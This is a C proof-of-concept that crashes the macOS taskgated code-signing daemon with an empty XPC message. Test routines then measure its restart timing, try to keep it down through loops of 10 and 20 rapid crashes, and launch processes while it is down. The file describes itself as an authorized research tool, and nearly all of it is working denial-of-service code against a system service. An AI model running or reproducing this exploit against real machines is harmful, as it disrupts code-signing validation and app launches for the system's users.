/*
 * taskgated_crash_poc.c — taskgated crash reproduction & DoS assessment
 *
 * Phase 10.3: taskgated crashes on empty XPC message.
 * Tests: crash reproducibility, restart speed, sustained DoS impact.
 *
 * taskgated handles code signing validation for process execution.
 * Crashing it could delay app launches and code signing checks.
 *
 * Authorized security research tool — MacBook Air M5 (T8142)
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dispatch/dispatch.h>
#include <xpc/xpc.h>
#include <mach/mach_time.h>
#include <signal.h>
#include <spawn.h>

extern char **environ;

static uint64_t now_us(void) {
    static mach_timebase_info_data_t tb;
    if (tb.denom == 0) mach_timebase_info(&tb);
    return (mach_absolute_time() * tb.numer / tb.denom) / 1000;
}

/* Send empty XPC message to taskgated and measure crash timing */
static int crash_taskgated(int verbose) {
    uint64_t t0 = now_us();

    xpc_connection_t conn = xpc_connection_create_mach_service(
        "com.apple.taskgated", NULL, 0);
    if (!conn) return -1;

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    __block int result = 0;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);

    xpc_connection_send_message_with_reply(conn, msg, dispatch_get_global_queue(0, 0),
        ^(xpc_object_t reply) {
            uint64_t elapsed = now_us() - t0;
            if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) {
                result = 1; /* CRASHED */
                if (verbose)
                    printf("    CRASHED (%llu us)\n", elapsed);
            } else if (reply == XPC_ERROR_CONNECTION_INVALID) {
                result = -1;
                if (verbose)
                    printf("    INVALID (%llu us)\n", elapsed);
            } else if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                result = 0;
                if (verbose) {
                    printf("    REPLIED (%llu us): ", elapsed);
                    char *desc = xpc_copy_description(reply);
                    printf("%s\n", desc ? desc : "?");
                    if (desc) free(desc);
                }
            } else {
                result = 0;
                if (verbose)
                    printf("    OTHER (%llu us)\n", elapsed);
            }
            dispatch_semaphore_signal(sem);
        });

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));

    xpc_release(msg);
    xpc_connection_cancel(conn);
    return result;
}

/*
 * Test 1: Basic crash reproduction
 */
static void test_crash_repro(void) {
    printf("\n=== TEST 1: Crash Reproduction (3 attempts) ===\n\n");

    for (int i = 0; i < 3; i++) {
        printf("  Attempt %d: ", i + 1);
        int r = crash_taskgated(1);
        if (r != 1) printf("    (did not crash: result=%d)\n", r);
        usleep(500000); /* 500ms between attempts to let launchd restart */
    }
}

/*
 * Test 2: Restart timing — how fast does launchd restart taskgated?
 */
static void test_restart_timing(void) {
    printf("\n=== TEST 2: Restart Timing ===\n\n");

    /* Crash taskgated */
    printf("  Crashing taskgated...\n");
    crash_taskgated(0);

    /* Try reconnecting at intervals */
    int intervals_ms[] = {50, 100, 200, 500, 1000, 2000, 3000, 5000};
    for (int i = 0; i < 8; i++) {
        usleep(intervals_ms[i] * 1000);
        printf("  +%4dms: ", intervals_ms[i]);

        xpc_connection_t conn = xpc_connection_create_mach_service(
            "com.apple.taskgated", NULL, 0);
        if (!conn) { printf("NO CONNECTION\n"); continue; }

        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
        xpc_connection_resume(conn);

        /* Send a ping */
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "test", "ping");

        __block int ok = 0;
        dispatch_semaphore_t sem = dispatch_semaphore_create(0);
        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_global_queue(0, 0),
            ^(xpc_object_t reply) {
                if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) {
                    printf("CRASHED AGAIN");
                    ok = -1;
                } else if (reply == XPC_ERROR_CONNECTION_INVALID) {
                    printf("INVALID (still restarting)");
                } else {
                    printf("RESPONDED");
                    ok = 1;
                }
                printf("\n");
                dispatch_semaphore_signal(sem);
            });

        dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 3 * NSEC_PER_SEC));
        xpc_release(msg);
        xpc_connection_cancel(conn);

        if (ok == -1) {
            printf("  (waiting longer for restart...)\n");
            usleep(2000000); /* wait 2s extra */
        }
    }
}

/*
 * Test 3: Sustained crash loop — can we keep taskgated down?
 */
static void test_sustained_dos(void) {
    printf("\n=== TEST 3: Sustained Crash Loop (10 rapid crashes) ===\n\n");

    int crashes = 0;
    int failures = 0;

    for (int i = 0; i < 10; i++) {
        uint64_t t0 = now_us();
        int r = crash_taskgated(0);
        uint64_t elapsed = now_us() - t0;

        if (r == 1) {
            crashes++;
            printf("  [%2d] CRASHED (%llu us) — total crashes: %d\n", i, elapsed, crashes);
        } else {
            failures++;
            printf("  [%2d] FAILED (result=%d, %llu us)\n", i, r, elapsed);
        }

        /* Minimal wait between crashes */
        usleep(100000); /* 100ms */
    }

    printf("\n  Results: %d crashes, %d failures out of 10 attempts\n", crashes, failures);
    printf("  launchd restart rate: taskgated restarted %d times in rapid succession\n", crashes);
}

/*
 * Test 4: Impact assessment — can we still launch processes while taskgated is down?
 */
static void test_impact(void) {
    printf("\n=== TEST 4: Impact Assessment — Process Launch During Crash ===\n\n");

    /* Crash taskgated */
    printf("  Crashing taskgated...\n");
    crash_taskgated(0);

    /* Immediately try to launch a process */
    printf("  Launching /usr/bin/true immediately after crash...\n");
    {
        uint64_t t0 = now_us();
        pid_t pid;
        char *argv[] = {"/usr/bin/true", NULL};
        int ret = posix_spawn(&pid, "/usr/bin/true", NULL, NULL, argv, environ);
        if (ret == 0) {
            int status;
            waitpid(pid, &status, 0);
            uint64_t elapsed = now_us() - t0;
            printf("    /usr/bin/true: exit=%d (%llu us)\n",
                   WEXITSTATUS(status), elapsed);
        } else {
            printf("    /usr/bin/true: spawn failed: %d (%s)\n", ret, strerror(ret));
        }
    }

    /* Try launching a signed app */
    printf("  Launching /usr/bin/uname immediately after crash...\n");
    {
        uint64_t t0 = now_us();
        pid_t pid;
        char *argv[] = {"/usr/bin/uname", "-a", NULL};
        int ret = posix_spawn(&pid, "/usr/bin/uname", NULL, NULL, argv, environ);
        if (ret == 0) {
            int status;
            waitpid(pid, &status, 0);
            uint64_t elapsed = now_us() - t0;
            printf("    /usr/bin/uname: exit=%d (%llu us)\n",
                   WEXITSTATUS(status), elapsed);
        } else {
            printf("    /usr/bin/uname: spawn failed: %d (%s)\n", ret, strerror(ret));
        }
    }

    /* Now crash and try launching multiple things rapidly */
    printf("\n  Crash + rapid process launch test:\n");
    crash_taskgated(0);
    usleep(10000); /* 10ms */

    for (int i = 0; i < 5; i++) {
        uint64_t t0 = now_us();
        pid_t pid;
        char *argv[] = {"/usr/bin/true", NULL};
        int ret = posix_spawn(&pid, "/usr/bin/true", NULL, NULL, argv, environ);
        if (ret == 0) {
            int status;
            waitpid(pid, &status, 0);
            uint64_t elapsed = now_us() - t0;
            printf("    [%d] true: %llu us (exit=%d)\n", i, elapsed, WEXITSTATUS(status));
        } else {
            printf("    [%d] true: SPAWN FAILED: %s\n", i, strerror(ret));
        }
    }
}

/*
 * Test 5: Check launchd throttling — does rapid crashing trigger throttle?
 */
static void test_launchd_throttle(void) {
    printf("\n=== TEST 5: launchd Throttle Detection (20 rapid crashes) ===\n\n");

    for (int i = 0; i < 20; i++) {
        uint64_t t0 = now_us();
        int r = crash_taskgated(0);
        uint64_t elapsed = now_us() - t0;

        printf("  [%2d] %s (%llu us)\n", i,
               r == 1 ? "CRASHED" : (r == -1 ? "INVALID" : "OTHER"), elapsed);

        /* Check if crash time is increasing (throttle indicator) */
        usleep(50000); /* 50ms */
    }
}

int main(void) {
    printf("=== taskgated Crash PoC & DoS Assessment ===\n");
    printf("MacBook Air M5 (T8142), macOS 26.3.1\n");
    printf("PID: %d\n", getpid());
    printf("WARNING: This will crash taskgated repeatedly\n\n");

    test_crash_repro();
    test_restart_timing();
    test_sustained_dos();
    test_impact();
    test_launchd_throttle();

    printf("\n=== Complete ===\n");
    return 0;
}
